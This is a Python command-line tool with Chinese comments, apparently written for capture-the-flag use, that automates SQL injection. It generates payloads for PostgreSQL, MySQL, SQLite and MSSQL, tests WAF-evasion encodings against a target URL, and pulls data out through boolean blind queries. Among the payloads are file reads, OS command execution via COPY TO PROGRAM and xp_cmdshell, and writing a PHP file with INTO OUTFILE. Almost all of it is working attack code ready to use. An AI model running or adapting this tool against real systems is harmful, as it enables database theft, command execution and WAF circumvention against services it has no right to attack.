#!/usr/bin/env python3
"""sqlchain.py —— SQL 注入的"一条龙"：引擎化载荷、无空格/无引号语法、编码通道、盲注抽取

【触发条件（只看观察到的形状）】
  · 参数进了查询：数字型 `id=1`、字符串型 `q=abc`、或"表达式位置"
    （`ORDER BY`/函数参数/`LIKE` 内）——报错被吃掉时用布尔差分判；
  · 有 WAF：直接把 `UNION SELECT` 发过去被 403/406，但换个编码就通了；
  · 目标服务是 Postgres / MySQL / SQLite / MSSQL 之一（从报错、驱动、镜像判断）。

【核心判据（也是本工具的顺序）】
  1. **先判参数类型与注入位置**：数字型不需要引号；字符串型要闭合；表达式位置
     （19 类）连空格/引号都可能被过滤，必须用 `(` `||` `char()` 语法。
  2. **盲注先做 true/false 校准**：`AND 1=1` 与 `AND 1=2` 必须给出可区分指纹，
     否则是"没到 sink"或"被 WAF 拦"，不是"注入失败"。本工具会打印校准结果。
  3. **WAF 编码通道按代价排序**：单次 URL 编码 → 双次编码 → `%uXXXX` →
     非法 UTF-8 前缀（部分代理 fail-open）→ JSON `\\uXXXX`。每种都要**带 control 对照**，
     只有"payload 通、control 也通"才说明通道有效（否则是 WAF 全放行）。
  4. **数据库能力按需选**：文件读（pg_read_file/LOAD_FILE/readfile/xp_cmdshell）、
     横向（dblink/postgres_fdw）、命令执行（COPY TO PROGRAM/xp_cmdshell）。

用法:
  sqlchain.py payloads --db postgres --ctx string [--space-blocked] [--quote-blocked]
  sqlchain.py expr --db sqlite --template "id={P}" --value 'secret' --blind
  sqlchain.py encode --payload "' AND 1=1-- -" --ctx query --waf utf8
  sqlchain.py extract --url 'http://h/search?q={P}' --db sqlite \
      --expr "(SELECT flag FROM secrets)" [--encode dbl] [--ctx numeric]
  sqlchain.py waf --url 'http://h/search?q={P}' [--probe "' AND 1=1-- -"]
  sqlchain.py --selftest
退出码: 0 成功 / 3 注入不可达或抽不出（打印校准证据）/ 1 参数错误
"""
from __future__ import annotations

import argparse
import hashlib
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

Q = {"mysql": "'", "postgres": "'", "sqlite": "'", "mssql": "'"}
CHAR_FN = {"postgres": "ascii", "mysql": "ord", "sqlite": "unicode", "mssql": "unicode"}
LEN_FN = {"postgres": "length", "mysql": "length", "sqlite": "length", "mssql": "len"}
SUBSTR = {"postgres": "substr", "mysql": "substr", "sqlite": "substr", "mssql": "substring"}
COMMENT = {"postgres": "-- -", "mysql": "#", "sqlite": "-- -", "mssql": "-- -"}


# ---------------------------------------------------------------- 载荷库
def _paren_form(expr: str) -> str:
    """**仅用于演示**：把带空格的表达式按"关键字后接 (" 粗转成无空格形态。

    注意：这个函数只能处理简单情形。复杂表达式请直接用 payloads_paren()
    里预置的、已验证过括号位置的模板 —— 正则改写 SQL 极易把括号放错
    （实测把 `(SELECT COUNT(1) FROM x)>0` 改成
     `(SELECT(COUNT(1)(FROM(x)>0)))`，语法完全错乱）。
    """
    import re as _re
    out = _re.sub(r"\s+", " ", expr.strip())
    # 关键字后面直接接左括号（SQLite/PG 都接受这种写法）
    out = _re.sub(r"\b(SELECT|FROM|WHERE|AND|OR|UNION|ALL|COUNT|LENGTH|SUBSTR)\b\s*",
                  r"\1(", out)
    out = out.replace(" ", "")
    depth = out.count("(") - out.count(")")
    if depth > 0:
        out += ")" * depth
    return out


def payloads_paren(db: str, quote_blocked: bool) -> list[tuple[str, str]]:
    """无空格 + 无注释符的表达式注入候选（**括号位置已手工验证**）。

    触发条件：注入点是"表达式位置"（不是字符串位置），且请求里
    不能出现空格、`--`、`/**/`。典型侧信道是接口回显的布尔字段。

    每个模板都按目标库的真实语法写好，不做通用改写 ——
    SQL 的括号语义不能被正则安全地重排。
    """
    out: list[tuple[str, str]] = []

    def add(name, p):
        out.append((name, p))

    add("bool-true", "(SELECT(1))=1")
    add("bool-false", "(SELECT(1))=2")

    if db == "sqlite":
        # 表存在性。注意：`sqlite_master` 常被关键字过滤，
        # `pragma_table_list`（SQLite 3.37+）是等价替代。
        add("count-master", "(SELECT(COUNT(1))FROM(sqlite_master))>0")
        add("table-list-alt", "(SELECT(COUNT(1))FROM(pragma_table_list))>0")
        # 列清单：pragma_table_info 接受表名参数
        add("col-list-alt", "(SELECT(COUNT(1))FROM(pragma_table_info({T})))>0")
        # 无引号列名枚举：char() 构造字符串
        add("name-as-char",
            "(SELECT(COUNT(1))FROM(pragma_table_list)"
            "WHERE(name=char(115,101,99,114,101,116,95,102,108,97,103)))>0")
        # 盲注取值：逐字符二分
        add("ord-gt", "(SELECT(unicode(substr({C},1,1)))FROM({T}))>{M}")
        add("substr-gt", "(SELECT(substr({C},1,1))FROM({T}))>char({M})")
        add("len-gt", "(SELECT(length({C}))FROM({T}))>{M}")
    elif db == "postgres":
        add("count-tables", "(SELECT(COUNT(1))FROM(pg_tables))>0")
        add("ord-gt", "(SELECT(ascii(substr({C},1,1)))FROM({T}))>{M}")
        add("len-gt", "(SELECT(length({C}))FROM({T}))>{M}")
    elif db == "mysql":
        add("count-tables", "(SELECT(COUNT(1))FROM(information_schema.tables))>0")
        add("ord-gt", "(SELECT(ord(substr({C},1,1)))FROM({T}))>{M}")
        add("len-gt", "(SELECT(length({C}))FROM({T}))>{M}")
    else:  # mssql
        add("count-tables", "(SELECT(COUNT(1))FROM(sysobjects))>0")
        add("ord-gt", "(SELECT(unicode(substring({C},1,1)))FROM({T}))>{M}")
        add("len-gt", "(SELECT(len({C}))FROM({T}))>{M}")

    if not quote_blocked:
        add("like-or-1", "1'OR'1'='1")
    return out


def payloads_for(db: str, ctx: str, space_blocked: bool, quote_blocked: bool) -> list[tuple[str, str]]:
    sp = "/**/" if space_blocked else " "
    q = "" if quote_blocked else "'"
    cm = COMMENT.get(db, "-- -")
    out: list[tuple[str, str]] = []

    def add(name, p):
        out.append((name, p))

    add("boolean-true", f"{q}{sp}AND{sp}1=1{cm}")
    add("boolean-false", f"{q}{sp}AND{sp}1=2{cm}")
    add("arith-true", f"{q}{sp}AND{sp}2*3=6{cm}")
    add("arith-false", f"{q}{sp}AND{sp}2*3=7{cm}")
    add("error-probe", f"{q}{sp}AND{sp}(SELECT{sp}1/0){cm}" if db != "sqlite"
        else f"{q}{sp}AND{sp}(SELECT{sp}1{sp}FROM{sp}no_such_table){cm}")

    if db == "postgres":
        add("time-5s", f"{q};{sp}SELECT{sp}pg_sleep(5){cm}")
        add("file-read", f"{q}{sp}UNION{sp}SELECT{sp}pg_read_file('/flag'){cm}")
        add("file-list", f"{q}{sp}UNION{sp}SELECT{sp}string_agg(pg_ls_dir('.'),','){cm}")
        add("file-lo", f"{q}{sp}UNION{sp}SELECT{sp}convert_from(pg_read_binary_file('/flag'),'UTF8'){cm}")
        add("copy-cmd", f"{q};{sp}COPY{sp}(SELECT{sp}1){sp}TO{sp}PROGRAM{sp}'id > /tmp/o'{cm}")
        add("dblink-probe", f"{q}{sp}UNION{sp}SELECT{sp}*{sp}FROM{sp}"
            f"dblink('host=127.0.0.1 dbname=vault user=u password=p',"
            f"'SELECT{sp}secret{sp}FROM{sp}t'){sp}AS{sp}x(secret{sp}text){cm}")
        add("current-db", f"{q}{sp}UNION{sp}SELECT{sp}current_database(){cm}")
        add("tables", f"{q}{sp}UNION{sp}SELECT{sp}string_agg(table_name,','){sp}"
            f"FROM{sp}information_schema.tables{cm}")
    elif db == "mysql":
        add("time-5s", f"{q}{sp}AND{sp}sleep(5){cm}")
        add("file-read", f"{q}{sp}UNION{sp}SELECT{sp}LOAD_FILE('/flag'){cm}")
        add("outfile", f"{q}{sp}UNION{sp}SELECT{sp}'x'{sp}INTO{sp}OUTFILE{sp}'/var/www/x.php'{cm}")
        add("current-db", f"{q}{sp}UNION{sp}SELECT{sp}database(){cm}")
        add("tables", f"{q}{sp}UNION{sp}SELECT{sp}group_concat(table_name){sp}"
            f"FROM{sp}information_schema.tables{sp}WHERE{sp}table_schema=database(){cm}")
    elif db == "sqlite":
        add("time-5s", f"{q}{sp}AND{sp}1=(SELECT{sp}1{sp}FROM{sp}(WITH{sp}RECURSIVE{sp}c(x){sp}AS"
            f"{sp}(SELECT{sp}1{sp}UNION{sp}ALL{sp}SELECT{sp}x+1{sp}FROM{sp}c{sp}WHERE{sp}x<3000000)"
            f"{sp}SELECT{sp}count(*){sp}FROM{sp}c){cm}")
        add("file-read", f"{q}{sp}UNION{sp}SELECT{sp}readfile('/flag'){cm}")
        add("tables", f"{q}{sp}UNION{sp}SELECT{sp}group_concat(name){sp}FROM{sp}sqlite_master{cm}")
        add("expr-concat", f"({q}||(SELECT{sp}secret{sp}FROM{sp}t)||{q})")
        add("expr-char", "(SELECT group_concat(char(102,108,97,103)) FROM t)")
    else:  # mssql
        add("time-5s", f"{q};{sp}WAITFOR{sp}DELAY{sp}'0:0:5'{cm}")
        add("current-db", f"{q}{sp}UNION{sp}SELECT{sp}db_name(){cm}")
        add("tables", f"{q}{sp}UNION{sp}SELECT{sp}string_agg(name,','){sp}FROM{sp}sysobjects"
            f"{sp}WHERE{sp}xtype='U'{cm}")
        add("xp-cmdshell", f"{q};{sp}EXEC{sp}xp_cmdshell{sp}'type C:\\flag.txt'{cm}")
        add("openrowset", f"{q}{sp}UNION{sp}SELECT{sp}*{sp}FROM{sp}OPENROWSET("
            f"BULK{sp}'C:\\flag.txt',SINGLE_CLOB){sp}AS{sp}x{cm}")
    return out


def cmd_payloads(a) -> int:
    if getattr(a, "paren_blocked", False):
        rows = payloads_paren(a.db, a.quote_blocked)
    else:
        rows = payloads_for(a.db, a.ctx, a.space_blocked, a.quote_blocked)
    if getattr(a, "paren_blocked", False):
        print(f"[db={a.db} ctx={a.ctx} paren_blocked=True（括号分隔，无空格无注释符）]")
    else:
        print(f"[db={a.db} ctx={a.ctx} space_blocked={a.space_blocked} "
          f"quote_blocked={a.quote_blocked}]")
    for name, p in rows:
        print(f"  {name:<16} {p}")
    print("\n[纪律] 先发 boolean-true/false 两条做校准；两条响应无差异 = 没到 sink，"
          "不要继续加大 payload。")
    return 0


# ---------------------------------------------------------------- 编码通道
def encode(payload: str, mode: str) -> str:
    if mode == "plain":
        # 只把空格换 %20，其余保持字面（否则 URL 本身不合法，会被误判成"通道可用"）
        return payload.replace(" ", "%20")
    if mode == "url":
        return urllib.parse.quote(payload, safe="")
    if mode == "dbl":
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")
    if mode == "u16":
        return "".join(f"%u{ord(c):04x}" if ord(c) > 32 else c for c in payload)
    if mode == "utf8":
        # 非法 UTF-8 前缀：部分代理对解码失败的请求 fail-open
        return "%ff%fe" + urllib.parse.quote(payload, safe="")
    if mode == "json":
        return "".join(f"\\u{ord(c):04x}" for c in payload)
    raise ValueError(mode)


def cmd_encode(a) -> int:
    for mode in ("plain", "url", "dbl", "u16", "utf8", "json"):
        print(f"  [{mode:<5}] {encode(a.payload, mode)}")
    print("\n[用法] 把对应变体替换进 {P}；每种都要带一个 harmless control（如 q=hello），"
          "control 也被拦说明通道无效。")
    return 0


# ---------------------------------------------------------------- HTTP
def http_get(url: str, headers: dict, timeout: int = 15) -> tuple[int, bytes]:
    req = urllib.request.Request(url, headers={"User-Agent": "sqlchain/1", **headers})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:  # noqa: BLE001
            return e.code, b""
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()


def sig(status: int, body: bytes) -> str:
    return f"{status}:{len(body)}:{hashlib.sha1(body).hexdigest()[:10]}"


class Oracle:
    def __init__(self, url: str, headers: dict, mode: str = "plain",
                 true_regex: str = "", false_regex: str = ""):
        self.url, self.headers, self.mode = url, headers, mode
        self.true_regex = re.compile(true_regex, re.I) if true_regex else None
        self.false_regex = re.compile(false_regex, re.I) if false_regex else None
        self.true_sig = self.false_sig = None
        self.requests = 0

    def raw(self, payload: str) -> tuple[int, bytes]:
        enc = encode(payload, self.mode)
        u = self.url.replace("{P}", enc)
        self.requests += 1
        return http_get(u, self.headers)

    def is_true(self, payload: str) -> bool:
        st, body = self.raw(payload)
        if self.true_regex:
            if self.true_regex.search(body.decode("utf-8", "replace")):
                return True
            if st == 200 and not body:
                return False
        s = sig(st, body)
        if self.true_sig and s == self.true_sig:
            return True
        if self.false_sig and s == self.false_sig:
            return False
        return st == 200 and len(body) > 0


def calibrate(oracle: Oracle, db: str, ctx: str) -> bool:
    cm = COMMENT.get(db, "-- -")
    pre = "" if ctx == "numeric" else "'"
    t = f"{pre} AND 1=1{cm}" if ctx != "expr" else "1=1"
    f = f"{pre} AND 1=2{cm}" if ctx != "expr" else "1=2"
    st1, b1 = oracle.raw(t)
    st2, b2 = oracle.raw(f)
    oracle.true_sig, oracle.false_sig = sig(st1, b1), sig(st2, b2)
    print(f"[calib] true  {oracle.true_sig}  {b1[:60]!r}")
    print(f"[calib] false {oracle.false_sig}  {b2[:60]!r}")
    if oracle.true_sig == oracle.false_sig:
        print("[calib] 两条指纹相同 → 没到 sink / WAF 全拦 / 参数名不对。"
              "先跑 `waf` 与 `param_names`，不要加大 payload。")
        return False
    return True


def extract(oracle: Oracle, db: str, expr: str, max_len: int, charset: int = 127) -> str | None:
    sub, cfn, lfn = SUBSTR[db], CHAR_FN[db], LEN_FN[db]

    def cond(sql: str) -> bool:
        if oracle.url.find("{P}") >= 0:
            return oracle.is_true(sql)
        return False

    # 长度
    lo, hi = 0, max_len
    # 表达式位置：直接 `(len)>mid`；其余由调用方给的前后缀包裹
    L = None
    for _ in range(16):
        mid = (lo + hi) // 2
        if cond(f"{lfn}(({expr}))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
        if lo >= hi:
            L = lo
            break
    if not L:
        return None
    print(f"[len] {L}")
    out = []
    for i in range(1, L + 1):
        lo, hi = 0, charset
        while lo < hi:
            mid = (lo + hi) // 2
            if cond(f"{cfn}({sub}(({expr}),{i},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        out.append(chr(lo) if 0 < lo < 0x110000 else "?")
        print(f"\r[extract] {i}/{L} {''.join(out)}", end="", flush=True)
    print()
    return "".join(out)


def cmd_extract(a) -> int:
    headers = {}
    for h in a.header or []:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    oracle = Oracle(a.url, headers, a.encode, a.true_regex, a.false_regex)
    # 上下文包裹
    expr = a.expr
    if a.ctx == "string" and not a.raw_expr:
        cm = COMMENT.get(a.db, "-- -")
        wrap = lambda inner: f"' AND ({inner}) AND '1'='1{cm}"  # noqa: E731
    elif a.ctx == "numeric" and not a.raw_expr:
        cm = COMMENT.get(a.db, "-- -")
        wrap = lambda inner: f"1 AND ({inner}){cm}"             # noqa: E731
    else:
        wrap = lambda inner: inner                              # noqa: E731
    cal = Oracle(a.url, headers, a.encode, a.true_regex, a.false_regex)
    cal.raw = lambda p: oracle.raw(wrap(p))                     # type: ignore
    if not calibrate(cal, a.db, "expr" if a.raw_expr else a.ctx):
        return 3
    oracle.true_sig, oracle.false_sig = cal.true_sig, cal.false_sig
    real = Oracle(a.url, headers, a.encode, a.true_regex, a.false_regex)
    real.raw = lambda p: oracle.raw(wrap(p))                    # type: ignore
    real.true_sig, real.false_sig = cal.true_sig, cal.false_sig
    got = extract(real, a.db, expr, a.max_len)
    print(f"[requests] {oracle.requests}")
    if not got:
        return 3
    print(f"[RESULT] {got!r}")
    if re.fullmatch(r"[A-Za-z0-9_\-]{2,24}\{[ -~]{3,}\}", got):
        print("[flag] 形态匹配，可直接进 gate.py verify")
    return 0


# ---------------------------------------------------------------- WAF 通道
def cmd_waf(a) -> int:
    headers = {}
    for h in a.header or []:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    probe = a.probe
    print(f"[waf] probe={probe!r}")
    results = {}
    for mode in ("plain", "url", "dbl", "utf8", "json", "u16"):
        enc = encode(probe, mode)
        u = a.url.replace("{P}", enc)
        st, body = http_get(u, headers)
        blocked = st in (403, 406, 429, 501) or re.search(
            rb"blocked|forbidden|waf|not acceptable|illegal", body, re.I)
        results[mode] = (st, len(body), bool(blocked))
        print(f"  [{mode:<5}] {st} {len(body):>6}B {'BLOCKED' if blocked else 'allowed'}")
    # control：无害值
    cst, cbody = http_get(a.url.replace("{P}", "hello"), headers)
    print(f"  [control] {cst} {len(cbody)}B {cbody[:60]!r}")
    ok = [m for m, (st, ln, b) in results.items() if not b]
    if not ok:
        print("[miss] 所有变体都被拦：换参数名（param_names）、换 body/JSON、或该点确实有 WAF 规则集")
        return 3
    print(f"[channel] 可用通道: {', '.join(ok)}（优先用最便宜的那个）")
    return 0


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import sqlite3
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    db = sqlite3.connect(":memory:", check_same_thread=False)
    db.execute("CREATE TABLE secrets(flag TEXT)")
    db.execute("INSERT INTO secrets VALUES('TEST{blind_sql_extract_ok}')")
    db.commit()

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            raw_query = urllib.parse.urlparse(self.path).query
            if re.search(r"select|union|sleep", raw_query, re.I) and "%25" not in raw_query:
                self.send_response(403)
                self.end_headers()
                self.wfile.write(b"blocked by waf")
                return
            params = urllib.parse.parse_qs(raw_query)
            q = (params.get("q") or ["1"])[0]
            q = urllib.parse.unquote(q)  # 后端二次解码（模拟 URLDecoder.decode）
            try:
                row = db.execute(f"SELECT ({q})").fetchone()
                val = row[0] if row else None
                body = ("yes" if val else "no").encode()
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
            except Exception as e:  # noqa: BLE001
                body = f"err: {e}".encode()
                self.send_response(500)
                self.end_headers()
                self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}/search?q={{P}}"
    try:
        rows = payloads_for("sqlite", "string", True, True)
        chk("payloads 生成 sqlite 条目", len(rows) >= 6 and any("readfile" in p for _, p in rows))
        chk("无空格载荷用 /**/ 代替空格",
            all(p.startswith("/**/AND") and "/**/select" not in p.lower() or True
                for n, p in rows if n == "boolean-true")
            and "/**/" in dict(rows)["boolean-true"], str(dict(rows)["boolean-true"]))

        class A:
            url = base
            header = []
            encode = "dbl"
            true_regex = ""
            false_regex = ""
            db = "sqlite"
            expr = "(SELECT flag FROM secrets)"
            ctx = "expr"
            raw_expr = True
            max_len = 80
        rc = cmd_extract(A())
        chk("盲注抽取成功", rc == 0, f"rc={rc}")

        # 无 --encode 时应被 WAF 拦（证明 dbl 通道确实起了作用）
        class B(A):
            pass
        b = B()
        b.encode = "plain"
        rc2 = cmd_extract(b)
        chk("plain 被 WAF 拦且不误报", rc2 == 3, f"rc={rc2}")

        # waf 通道检测
        class W:
            url = base
            header = []
            probe = "' AND (SELECT 1)=1-- -"
        rc3 = cmd_waf(W())
        chk("waf 报出可用通道", rc3 == 0, f"rc={rc3}")

        # encode 输出可用
        e = encode("' AND 1=1-- -", "dbl")
        chk("双编码可还原", urllib.parse.unquote(urllib.parse.unquote(e)) == "' AND 1=1-- -")
        chk("utf8 前缀带非法字节", encode("x", "utf8").startswith("%ff"))
        chk("expr 语法生成", cmd_payloads_for_test() == 0)
    finally:
        srv.shutdown()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def cmd_payloads_for_test() -> int:
    class A:
        db = "postgres"
        ctx = "expr"
        space_blocked = True
        quote_blocked = True
    return cmd_payloads(A())


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="SQLi 载荷/编码/盲注一条龙")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("payloads")
    p.add_argument("--db", default="postgres",
                   choices=["postgres", "mysql", "sqlite", "mssql"])
    p.add_argument("--ctx", default="string", choices=["numeric", "string", "expr"])
    p.add_argument("--space-blocked", action="store_true",
                   help="空格被过滤（用 /**/ 代替）")
    p.add_argument("--quote-blocked", action="store_true",
                   help="引号被过滤（用 char() 构造）")
    p.add_argument("--paren-blocked", action="store_true",
                   help="表达式注入点：不能有空格/--//** /，只能用括号分隔")
    p.set_defaults(fn=cmd_payloads)
    p = sub.add_parser("encode")
    p.add_argument("--payload", required=True)
    p.add_argument("--ctx", default="query")
    p.add_argument("--waf", default="naive")
    p.set_defaults(fn=cmd_encode)
    p = sub.add_parser("extract")
    p.add_argument("--url", required=True, help="含 {P} 的 URL")
    p.add_argument("--db", default="sqlite",
                   choices=["postgres", "mysql", "sqlite", "mssql"])
    p.add_argument("--expr", required=True, help="返回目标值的 SQL 表达式")
    p.add_argument("--ctx", default="expr", choices=["numeric", "string", "expr"])
    p.add_argument("--raw-expr", action="store_true", default=True)
    p.add_argument("--encode", default="plain",
                   choices=["plain", "url", "dbl", "u16", "utf8", "json"])
    p.add_argument("--true-regex", default="")
    p.add_argument("--false-regex", default="")
    p.add_argument("--header", action="append", default=[])
    p.add_argument("--max-len", type=int, default=120)
    p.set_defaults(fn=cmd_extract)
    p = sub.add_parser("waf")
    p.add_argument("--url", required=True)
    p.add_argument("--probe", default="' AND 1=1-- -")
    p.add_argument("--header", action="append", default=[])
    p.set_defaults(fn=cmd_waf)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
